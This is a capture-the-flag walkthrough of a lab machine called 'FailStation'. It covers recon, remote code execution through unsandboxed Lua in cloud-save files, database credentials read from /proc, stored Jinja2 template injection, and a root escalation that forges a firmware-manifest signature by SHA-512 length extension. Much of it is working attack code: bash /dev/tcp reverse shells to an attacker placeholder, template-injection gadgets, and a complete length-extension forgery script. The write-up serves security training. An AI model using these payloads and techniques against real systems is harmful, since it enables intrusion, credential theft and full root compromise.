# FailStation

## Find Open Ports and Services Running on the Target IP

Lab context: target `<target_ip>`, attacker tun0 `<attacker_ip>`. Other masked placeholders used below: `<fs_session>` (the session cookie the app issues), `<db_password>` (the MySQL `fsn` user password). Flag values are omitted throughout.

Command:

```bash
nmap -sC -sV <target_ip> -oA nmap_output
```

The scan reveals two services:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    nginx
|_http-title: FailStation: Play has absolute limits
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- `22/tcp` OpenSSH is current and credential-less here — not the way in. The box lives behind the web service on port 80.
- Only two ports. That is deliberate: everything after the foothold is **internal** (a cloud-save service, a MySQL database, and a Flask leaderboard on loopback) and only surfaces once you're executing code on the box.

The title references a hostname-driven app. Pin the vhost:

```bash
echo "<target_ip> failstation.htb" | sudo tee -a /etc/hosts
```

---

## Fingerprint the Web Application

Command:

```bash
whatweb http://failstation.htb/
curl -sI http://failstation.htb/
```

```text
http://failstation.htb/ [200 OK] HTML5, HTTPServer[nginx], PasswordField[password], Script, Title[FailStation: Play has absolute limits], nginx
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/html
Content-Length: 40367
last-modified: ...
accept-ranges: bytes
```

- A static HTML page (fixed `Content-Length`, `last-modified`, `accept-ranges`) with a **login form** — no `X-Powered-By`, so the auth isn't a classic server-rendered backend at this path.

Reading the page source exposes the real backend — an inline comment and a JSON API:

```javascript
// Sign up / sign in against the Axum API.
...
await postJson(`/api/${signMode}`, fields)   // POST /api/signup | /api/signin
fetch('/api/me')                              // session check on load
```

So the backend is a **Rust/Axum** JSON API. Enumerating it (authenticated, with the session cookie) yields exactly six routes:

```text
POST /api/signup     {name,email,password}
POST /api/signin     {email,password}
POST /api/signout
GET  /api/me
GET  /api/catalog    (authenticated — not referenced by the public page)
POST /api/purchase   {slug}
```

Register and inspect the session:

```bash
curl -s -i -X POST http://failstation.htb/api/signup -H 'Content-Type: application/json' \
  -d '{"name":"Patrick Jane","email":"patrick@failstation.htb","password":"Password@123"}'
```

```text
set-cookie: fs_session=<fs_session>; Path=/; Max-Age=2592000; HttpOnly; SameSite=Lax
{"name":"Patrick Jane","email":"patrick@failstation.htb"}
```

- `fs_session` is a **64-hex (32-byte) opaque, server-side session ID** — not a JWT, not tamperable, not brute-forceable. No client-side auth bug here.

> **Rabbit hole — the economy.** `GET /api/catalog` exposes a game store (`credit_cents`, per-game `price_cents`/`owned`) and `POST /api/purchase {slug}` spends credit. It is a dead end: the credit check runs *before* debit (no integer underflow — `"Not enough ... credit"`), and the `slug` is validated against the catalog before use (`"No such game"` for `' OR '1'='1`, `../../etc/passwd`, etc. — no SQLi, no traversal). The foothold is **not** on the website. It's in the official client.

---

## Enumerate the Official Client — Find the Hidden Service

The page offers a downloadable client (`/downloads/failstation-client`). A bespoke client is the richest recon artifact on the box — it knows every host and route the developers built. Pull it and identify it:

```bash
curl -s http://failstation.htb/downloads/failstation-client -o fsclient
chmod +x fsclient
file fsclient
```

```text
fsclient: ELF 64-bit LSB pie executable, x86-64, dynamically linked, ... stripped
```

- Static `strings`/`rabin2 -zz` return no URLs, routes, or secrets — the binary is a **stripped Rust GUI** (it links X11/XCB; its HTTP client is `ureq`) that **assembles its strings at runtime**. Don't grep it — *run* it.

Run it with a capture running and drive the GUI:

```bash
sudo tcpdump -i tun0 -A -s0 'host <target_ip> and tcp'
./fsclient
```

Walking the window:

1. It opens on a **sign-in screen** — "Fail Station / Sign in to own nothing" with *Full legal name*, *Email*, *Password*, and the hint **"Same account as the website."** Sign in with the account registered earlier (`Patrick Jane` / `patrick@failstation.htb` / `Password@123`); the header then shows you signed in as **Patrick Jane**. In the capture this is just `POST /api/signin` → `GET /api/catalog` (both `Host: failstation.htb`, `User-Agent: ureq/2.12.1`) — nothing new yet.
2. Open a game you own and find its **Save Data** panel: *"Playing auto-syncs to the cloud. Export the save to a file, or import one back."* with a `saves/flapital.prf` entry and **Export to file** / **Import file** buttons (plus *"No cloud save for flapital yet — play it once to create one."*).
3. Hit **Play** once, then **Export** / let it auto-sync. The save writes locally, but the cloud sync **fails with a DNS error that leaks a second vhost**:

```text
Can't reach the server: http://fsn.failstation.htb/api/saves/flapital:
Dns Failed: resolve dns name 'fsn.failstation.htb:80'
```

- `fsn` is an abbreviation, not a dictionary word — a `Host:`-header vhost fuzz would never have found it. You find non-dictionary hostnames *referenced* in an artifact (here, the client), not by brute force.

Pin it:

```bash
echo "<target_ip> fsn.failstation.htb" | sudo tee -a /etc/hosts
curl -s http://fsn.failstation.htb/
```

```text
FailStation Cloud Save Service.
Your saves run on our servers so your progress syncs everywhere.
Use the FailStation client to import and export saves.
```

---

## Foothold — Server-Side Lua Execution via Cloud Saves (→ www-data)

In the client's **Save Data** panel, select `flapital`, hit **Play** once to create a save, then **Export to file** — this writes `saves/flapital.prf` locally (the one GUI-only step; everything after is CLI). Inspect it:

```bash
F=$(find ~ -name 'flapital.prf' 2>/dev/null | head -1)
cat "$F"
```

```text
FSSflapital     // FailStation Cloud profile
seta player_name "Patrick Jane"
...
sets save_version "1.04"
-- FailStation Cloud save logic for flapital
local score = save.score
return { score = score }
```

- A binary header (`FSSV` magic, slug, two int fields) followed by a **text blob read to end-of-file** containing an idTech-style cvar config **and a trailing Lua script**. The server runs that Lua on import to compute your score — and it is **not sandboxed**.

The save endpoint takes **POST** (`PUT` → `405 allow: POST,GET,HEAD`). Inject an `os.execute` into the Lua ahead of the score logic. Since the blob is read to EOF with no length/checksum, you can insert freely:

```python
# build evil.prf — insert a reverse shell into the Lua chunk
data = open('saves/flapital.prf','rb').read()
payload = b"os.execute(\"bash -c 'bash -i >& /dev/tcp/<attacker_ip>/8888 0>&1'\")\n"
i = data.find(b'local score')
open('evil.prf','wb').write(data[:i] + payload + data[i:])
```

Catch it:

```bash
# listener
nc -lvnp 8888
# import the malicious save to the cloud-save vhost (uses the same fs_session cookie)
curl -s -i -X POST http://fsn.failstation.htb/api/saves/flapital \
  -b "fs_session=<fs_session>" --data-binary @evil.prf -H 'Content-Type: application/octet-stream'
```

```text
HTTP/1.1 400 Bad Request
{"error":"Save logic took too long and was stopped."}

# on the listener:
www-data@failstation:/srv/failstation/dist$
```

- The `400` is expected — `os.execute` blocks while the shell is open, tripping the server's Lua timeout — but the shell already connected.

> Stabilise the shell: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, then `Ctrl-Z`, `stty raw -echo; fg`, `export TERM=xterm`. If the timeout kills the child, re-fire with a detached payload: `os.execute("setsid bash -c '...' &")`.

---

# Lateral Movement

## Credentials from /proc

A container/service foothold means asking "what does this process hold?" The `fsn` service runs as www-data, so its environment is readable:

```bash
cat /proc/$(pgrep -n -f fsn)/environ | tr '\0' '\n'
```

```text
DATABASE_URL=mysql://fsn:<db_password>@127.0.0.1:3306/failstation
BIND_ADDR=127.0.0.1:8081
```

- A MySQL `DATABASE_URL` with the `fsn` user password, and the service's own loopback bind. The database is the pivot to the next user.

---

## Map the Internal Leaderboard

Enumerate loopback services:

```bash
ss -ltnp
```

```text
127.0.0.1:9000   (odd one out)
127.0.0.1:3306   mysql
127.0.0.1:8080   (main Axum app behind nginx)
127.0.0.1:8081   fsn
0.0.0.0:80       nginx
0.0.0.0:22       sshd
```

Fingerprint `9000`:

```bash
curl -s -D- http://127.0.0.1:9000/
```

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.3 Python/3.13.5
{"endpoints":["/api/v1/top"],"note":"internal use only","service":"fs-leaderboard","version":"2.4"}
```

- A **Flask leaderboard** running as **fs-leaderboard**, one endpoint: `/api/v1/top`.

There is no `mysql` client on the box, but the Flask app needs a Python driver — use `pymysql` directly to dump the schema:

```python
import pymysql
c=pymysql.connect(host='127.0.0.1',user='fsn',password='<db_password>',database='failstation').cursor()
c.execute("show tables"); print([r[0] for r in c.fetchall()])
c.execute("describe leaderboard"); print(c.fetchall())
```

```text
TABLES: ['games', 'leaderboard', 'saves', 'sessions']
leaderboard: user_id, game_id, display_name(varchar190), score(varchar190), rank_score(bigint), updated_at
```

The leaderboard output formats each row's `display_name` into a `line` string:

```bash
curl -s http://127.0.0.1:9000/api/v1/top
```

```text
{"flapital":{"entries":[{"line":"#1 NeonJester81 — 1775 pts","name":"NeonJester81",...}]}}
```

- `line` is built with `render_template_string` and the player **name** interpolated — a **stored SSTI** (Jinja2) injection point. `rank_score` is the ranking key: set it huge to force rank #1 so our poisoned row renders.
- `games`: `flapital` = `game_id 2`. From `sessions`, the newest row (matching our login time) is **our `user_id` (101)**.

---

## SSTI → fs-leaderboard (user.txt)

Confirm the injection harmlessly with `{{7*7}}`:

```python
import pymysql
conn=pymysql.connect(host='127.0.0.1',user='fsn',password='<db_password>',database='failstation')
cur=conn.cursor()
cur.execute("SELECT user_id FROM sessions ORDER BY created_at DESC LIMIT 1"); uid=cur.fetchone()[0]
cur.execute("""INSERT INTO leaderboard (user_id,game_id,display_name,score,rank_score,updated_at)
VALUES (%s,2,%s,'9999999',9999999,NOW())
ON DUPLICATE KEY UPDATE display_name=VALUES(display_name),score=VALUES(score),rank_score=VALUES(rank_score),updated_at=NOW()""",
(uid,"{{7*7}}"))
conn.commit()
```

```bash
curl -s http://127.0.0.1:9000/api/v1/top | grep '#1'
# -> {"line":"#1 49 — 9999999 pts","name":"{{7*7}}","rank":1,...}
```

- `{{7*7}}` → `49` in the rendered `line`. SSTI confirmed. Escalate to RCE with a Jinja2 gadget (the parameterised query handles quoting; `setsid` detaches so the render returns cleanly):

```python
payload="{{ cycler.__init__.__globals__.os.popen('setsid bash -c \"bash -i >& /dev/tcp/<attacker_ip>/9999 0>&1\" &').read() }}"
# re-run the same INSERT/UPDATE with this payload as display_name
```

```bash
# listener
nc -lvnp 9999
# trigger the render ON the box (9000 is loopback-only)
curl -s http://127.0.0.1:9000/api/v1/top
```

```text
fs-leaderboard@failstation:/opt/fs-leaderboard$
cat ~/user.txt   # -> User flag retrieved
```

- `id` shows `groups=987(fs-svcs)` — that group is the key to root.

> Fallback gadgets if `os` isn't in that module's globals: `{{ cycler.__init__.__globals__.__builtins__['__import__']('os').popen(...).read() }}`, or `lipsum.__globals__` / `get_flashed_messages.__globals__`. The `display_name` column is `varchar(190)` — all of these fit.

---

# Privilege Escalation

## Enumerate the Update Verifier

What can `fs-svcs` write, and what runs as root against it?

```bash
id                                     # groups=987(fs-svcs)
find / -group fs-svcs ! -type l 2>/dev/null
ls -la /etc/incron.d/
grep -rn 'KEY_FILE\|INCOMING' /usr/local/sbin/fw-verify
```

```text
/var/lib/failstation/updates/incoming      <-- fs-svcs writable (drop dir)
/etc/incron.d/fw-verification               <-- root incron watches the drop dir
/usr/local/sbin/fw-verify:  KEY_FILE = "/etc/failstation/update.key"  # os.urandom(16)
                            INCOMING = "/var/lib/failstation/updates/incoming"
```

Read the verifier `/usr/local/sbin/fw-verify` (abridged to the decisive parts):

```python
def jget(data, field):
    last_brace = data.rfind(b'{')                       # (1) LAST JSON object wins
    return json.loads(data[last_brace:].decode()).get(field, "")

manifest = read_file(".../manifest.json", "rb")         # read_file strips the bytes
post_install = jget(manifest, "post_install")

want = hashlib.sha512(key + manifest).hexdigest()       # (2) prefix-MAC, NOT hmac
if not hmac.compare_digest(manifest_sig, want): sys.exit(1)

want = hmac.new(key, fw_data, hashlib.sha512).hexdigest()  # (3) real HMAC on firmware
if not hmac.compare_digest(fw_sig, want): sys.exit(1)

if post_install != "":
    path = os.path.join(tmp, post_install)
    os.chmod(path, 0o755)
    os.spawnv(os.P_NOWAIT, path, [path])                # (4) runs AS ROOT
```

Three design flaws combine:

- **(2) Manifest signature is `sha512(key ‖ message)`** — a raw prefix-MAC, not HMAC. **Length-extendable**, and the key length is leaked by the comment: **16 bytes**.
- **(3) Firmware signature is a real HMAC** — *not* forgeable. So we **reuse the original firmware and its signature untouched**; that check passes unchanged.
- **(1) + (4)** `jget` parses only the **last** `{...}` object, and `post_install` is executed as root. Append our own JSON object and it wins.

A valid `(message, signature)` pair to extend from is sitting on disk — the stock bundle:

```bash
mkdir -p /tmp/.x && cd /tmp/.x
cp /opt/failstation/firmware/firmware-14.10.fsup .
tar xf firmware-14.10.fsup                 # -> manifest.json, manifest.signature, firmware, firmware.signature
cat manifest.json; cat manifest.signature  # M (98 bytes after strip), S (128-hex sha512)
```

---

## Forge the Manifest via SHA-512 Length Extension

`hashpumpy`/`hash_extender` need OpenSSL dev headers that aren't present — so forge with a dependency-free pure-Python SHA-512 that derives its own constants and self-tests against `hashlib` before producing the forgery. Run it from `/tmp/.x` (where you extracted the bundle), since it reads/overwrites `manifest.json` and `manifest.signature` in place:

```python
#!/usr/bin/env python3
# SHA-512 length-extension forge for fw-verify's sha512(key||manifest) prefix-MAC.
import struct, base64, hashlib
MASK=(1<<64)-1
def rotr(x,n): return ((x>>n)|(x<<(64-n)))&MASK
def iroot(n,k):
    if n==0: return 0
    x=1<<((n.bit_length()+k-1)//k)
    while True:
        y=((k-1)*x+n//(x**(k-1)))//k
        if y>=x: break
        x=y
    while x**k>n: x-=1
    while (x+1)**k<=n: x+=1
    return x
def primes(m):
    ps=[];c=2
    while len(ps)<m:
        if all(c%p for p in ps if p*p<=c): ps.append(c)
        c+=1
    return ps
P=primes(80); K=[iroot(p<<192,3)&MASK for p in P]; IV=[iroot(p<<128,2)&MASK for p in P[:8]]
def compress(H,b):
    w=list(struct.unpack('>16Q',b))
    for i in range(16,80):
        s0=rotr(w[i-15],1)^rotr(w[i-15],8)^(w[i-15]>>7)
        s1=rotr(w[i-2],19)^rotr(w[i-2],61)^(w[i-2]>>6)
        w.append((w[i-16]+s0+w[i-7]+s1)&MASK)
    a,bb,c,d,e,f,g,h=H
    for i in range(80):
        S1=rotr(e,14)^rotr(e,18)^rotr(e,41); ch=(e&f)^((~e&MASK)&g)
        t1=(h+S1+ch+K[i]+w[i])&MASK
        S0=rotr(a,28)^rotr(a,34)^rotr(a,39); mj=(a&bb)^(a&c)^(bb&c); t2=(S0+mj)&MASK
        h=g;g=f;f=e;e=(d+t1)&MASK;d=c;c=bb;bb=a;a=(t1+t2)&MASK
    return [(x+y)&MASK for x,y in zip(H,[a,bb,c,d,e,f,g,h])]
def pad(ml):
    p=b'\x80'+b'\x00'*((112-(ml+1))%128); tb=ml*8
    return p+struct.pack('>QQ',(tb>>64)&MASK,tb&MASK)
def sha512(m):
    H=IV[:]; data=m+pad(len(m))
    for i in range(0,len(data),128): H=compress(H,data[i:i+128])
    return ''.join('%016x'%x for x in H)
assert sha512(b'abc')==hashlib.sha512(b'abc').hexdigest()      # self-test

M = open('manifest.json','rb').read().strip()                  # fw-verify strips before signing
S = open('manifest.signature').read().strip()                  # original sha512(key+M)
A = b'{"name":"pwn","version":"99.99","post_install":"pwn.sh"}' # our object = the LAST {...}
keylen=16
glue = pad(keylen+len(M)); processed = keylen+len(M)+len(glue)
H = list(struct.unpack('>8Q', bytes.fromhex(S)))
buf = A + pad(processed+len(A))
for i in range(0,len(buf),128): H=compress(H,buf[i:i+128])
open('manifest.json','wb').write(M+glue+A)                     # forged manifest
open('manifest.signature','w').write(''.join('%016x'%x for x in H))   # forged signature
```

- `new_manifest = M ‖ glue ‖ A`, and `sha512(key ‖ new_manifest) == new_signature` — forged knowing only the key *length* (16).
- `jget`'s `rfind('{')` reads **our** appended object → `post_install = pwn.sh`. The forged bytes start `{` and end `}`, so `fw-verify`'s `.strip()` is a no-op.

---

## Trigger and Obtain Root

Ship a `pwn.sh` (its content isn't signed) and bundle it with the untouched firmware + its valid HMAC signature. The service runs with `PrivateTmp`, so root's `/tmp` is a separate namespace — a dropped SUID file in `/tmp` is invisible to you. Use a **reverse shell** instead:

```bash
cd /tmp/.x     # where the forged manifest.json/signature + original firmware/firmware.signature live
cat > pwn.sh <<'EOF'
#!/bin/bash
setsid bash -c 'bash -i >& /dev/tcp/<attacker_ip>/7777 0>&1' &
EOF
chmod +x pwn.sh

# listener on the attacker box
nc -lvnp 7777

# build the bundle DIRECTLY into the watched dir so the incron path-trigger (IN_CLOSE_WRITE) fires
tar cf /var/lib/failstation/updates/incoming/pwn.fsup \
    manifest.json manifest.signature firmware firmware.signature pwn.sh
```

If the shell doesn't come back after a few seconds, the incron rule may watch `IN_MOVED_TO` rather than `IN_CLOSE_WRITE` — build the bundle elsewhere and `mv` it in so the move-event fires instead:

```bash
tar cf /tmp/.x/pwn.fsup manifest.json manifest.signature firmware firmware.signature pwn.sh
mv /tmp/.x/pwn.fsup /var/lib/failstation/updates/incoming/
```

```text
# /var/lib/failstation/logs/fw_verification.log
verifying firmware pwn 99.99
success pwn.fsup: signature verified for pwn:99.99 firmware
post-install: /tmp/tmp_xxxxxxx/pwn.sh for pwn 99.99 started with <pid>

# on the listener:
root@failstation:/#
cat /root/root.txt   # -> Root flag retrieved
```

- The forged manifest signature verified, the reused firmware HMAC verified, `post_install=pwn.sh` was extracted from our appended object, and the root incron job executed it → root shell.

> `PrivateTmp` gotcha: a first attempt that dropped a SUID bash to `/tmp` "ran" (the log confirmed `post-install ... started`) but left nothing visible — root's `/tmp` is namespaced. A reverse shell crosses the namespace cleanly. Confirm the theory with `ls /tmp/<the tmp dir from the log>` → "No such file".

> Cleanup: remove `pwn.fsup` artifacts from `incoming`, and the `{{7*7}}`/payload rows you inserted into the `leaderboard` table.

---

# Attack Chain

```text
External services (SSH 22 + HTTP 80 → failstation.htb)
  → Axum JSON API (signup/signin/me/catalog/purchase); opaque session, economy is a rabbit hole
  → official client (stripped Rust/ureq GUI) leaks hidden vhost fsn.failstation.htb (cloud saves)
  → malicious .prf cloud save: embedded, UNSANDBOXED Lua -> os.execute
     [POST /api/saves/<slug>]
  → reverse shell as www-data
  → /proc/<pid>/environ leaks MySQL DATABASE_URL (fsn:<db_password>)
  → internal Flask leaderboard (127.0.0.1:9000, runs as fs-leaderboard)
     → stored SSTI via render_template_string on display_name (DB-planted + maxed rank_score)
     → ().os.popen() reverse shell -> fs-leaderboard  [user.txt]
  → root update verifier /usr/local/sbin/fw-verify:
       manifest MAC = sha512(key||msg)  [prefix-MAC, LENGTH-EXTENDABLE, keylen 16]
       firmware MAC = real HMAC  [reuse original firmware + sig untouched]
       jget() = rfind('{') last-object-wins  +  post_install runs as root
     → forge manifest signature (SHA-512 length extension) + append post_install object
     → drop *.fsup in fs-svcs-writable incoming dir -> root incron -> post_install
     → reverse shell as root (PrivateTmp defeats /tmp file drops)
  → Root
```